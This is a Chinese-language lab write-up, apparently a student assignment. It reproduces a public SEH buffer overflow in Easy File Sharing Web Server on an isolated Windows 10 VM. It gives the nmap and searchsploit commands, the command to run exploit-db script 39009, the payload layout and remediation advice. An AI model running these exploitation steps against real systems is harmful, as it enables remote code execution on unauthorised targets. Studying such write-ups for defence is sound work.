---
layout: post
title: 网络安全作业：Windows 10 下 Easy File Sharing Web Server 溢出复现
date: 2026-12-06 12:00:00 +0800
categories: 网络安全 渗透测试
---

> 说明：本文在本地隔离的虚拟机环境中复现公开漏洞，靶机为课程实验用的 Windows 10 虚拟机，未对任何公网目标进行测试。文中 IP 以实际环境为准。

## 一、实验环境

- 攻击机：Kali Linux（Nmap 7.95）
- 靶机：Windows 10 虚拟机，IP `192.168.19.130`
- 靶机软件：Easy File Sharing Web Server，HTTP 端口 `8000`
- 网络：VMware NAT，攻击机与靶机同网段
- 工具：Nmap、searchsploit、Python 3（39009.py）

## 二、实验步骤

### 1. 靶机安装并启动 EFS

在 Windows 10 虚拟机中安装 Easy File Sharing Web Server。打开 EFS 控制台：

- `Port` 设为 `8000`
- 勾选 `Enable guest to login`
- 勾选 `Allow users to upload files to forums`
- 勾选 `Allow files to be overwritten`
- 底部状态栏显示 `[Web Server is online]`

在靶机里用浏览器访问 `http://127.0.0.1:8000`，能打开登录页说明服务正常。关闭 Windows 防火墙，或放行 8000 入站。

<!-- 插入图片：efs-01.png（EFS 控制台，端口 8000，online） -->
![EFS 控制台](/images/efs-01.png)

### 2. Nmap 识别服务

在 Kali 上执行：

```bash
nmap -sV -p 8000 192.168.19.130
```

输出中可以看到：

```text
8000/tcp open  http    Easy File Sharing Web Server httpd 6.9
MAC Address: ... (VMware)
Service Info: OS: Windows
```

`-sV` 的作用是识别服务版本，拿到 `Easy File Sharing Web Server` 和版本号后，才能去漏洞库匹配利用代码。

<!-- 插入图片：efs-02.png（nmap -sV 识别 EFS） -->
![nmap 识别 EFS](/images/efs-02.png)

### 3. searchsploit 查找 PoC

Kali 自带 exploit-db 离线库：

```bash
searchsploit easy file sharing
```

结果里找到：

```text
Easy File Sharing Web Server 7.2 - HEAD Request SEH Buffer Overflow | windows/remote/39009.py
```

把脚本复制到当前目录：

```bash
searchsploit -m 39009
```

如果 `-m` 不可用，直接复制：

```bash
cp /usr/share/exploitdb/exploits/windows/remote/39009.py .
```

<!-- 插入图片：efs-03.png（searchsploit 结果） -->
![searchsploit 结果](/images/efs-03.png)

### 4. 运行 39009.py

Kali 默认没有 Python 2，先转换语法：

```bash
2to3 -w 39009.py
python3 39009.py 192.168.19.130 8000
```

如果终端里有 `python2`，也可以直接：

```bash
python2 39009.py 192.168.19.130 8000
```

预期输出：

```text
Connecting to: 192.168.19.130:8000
Done...
```

靶机随后弹出计算器 `calc.exe`。本次在 Windows 10 虚拟机实测可以触发，截图 `efs-04.png` 为靶机桌面环境。

<!-- 插入图片：efs-04.png（靶机 Windows 10 桌面，EFS 已安装） -->
![靶机 Windows 10 桌面](/images/efs-04.png)

## 三、原理

EFS 的 HTTP 请求行解析存在栈缓冲区溢出：当 `HEAD` 请求行超过约 4061 字节时，会覆盖栈上的 SEH 链。

PoC 的利用链大致是：

```text
HEAD [4061 字节填充] [Next SEH 4 字节] [SEH Handler 4 字节] [NOP 滑板] [shellcode] HTTP/1.0
```

- 前 4061 字节的 `A` 填满缓冲区；
- 紧接着 4 字节覆盖 Next SEH；
- 再 4 字节覆盖 SEH Handler，指向 EFS 模块内的 `pop pop ret`；
- `pop pop ret` 执行后跳到 NOP 滑板，最终运行 `calc` shellcode。

这个 PoC 的 shellcode 是 `calc` payload，所以成功的表现是靶机弹出计算器，而不是拿到 shell。

## 四、常见问题

1. **版本不匹配**：`nmap -sV` 显示 6.9/7.2，但安装包是 2018.1，偏移可能对不上；换 7.2 安装包。
2. **系统不对**：中文 XP 的 DLL 基址和英文版不同；Win10/11 有 ASLR/DEP，部分环境可能打不通。本次 Windows 10 虚拟机实测可用，但不同补丁/版本结果可能不同。
3. **端口不通**：靶机防火墙没关，或 EFS 没启动；先在 Kali 上 `telnet 192.168.19.130 8000` 确认。
4. **Python 语法错误**：脚本是 Python 2 的 `print "..."`，用 `2to3` 转换或手动加括号。
5. **只看到 Done 没弹计算器**：先确认版本和系统，再检查 DEP/SEHOP 设置，不要盲目改偏移。

## 五、修复建议

- 升级到无漏洞的 EFS 版本，或停用不必要的 EFS 服务。
- 不要把 8000 端口直接暴露到公网；必须暴露时加 WAF/IPS 和访问控制。
- 对第三方组件做版本管理和漏洞扫描，关注 exploit-db、CVE。
- 最小权限运行服务，降低被利用后的影响。

## 六、截图清单

| 编号 | 截图内容 | 文件 |
|---|---|---|
| 1 | EFS 控制台，端口 8000，Web Server is online | `efs-01.png` |
| 2 | `nmap -sV` 识别 EFS | `efs-02.png` |
| 3 | `searchsploit` 结果 | `efs-03.png` |
| 4 | 靶机 Windows 10 桌面 | `efs-04.png` |

## 七、免责声明

本文所有操作均在本地隔离的虚拟机中完成，靶机为课程专用漏洞环境，利用代码来自公开的 Exploit-Database。请勿将相关技术用于任何未授权目标。
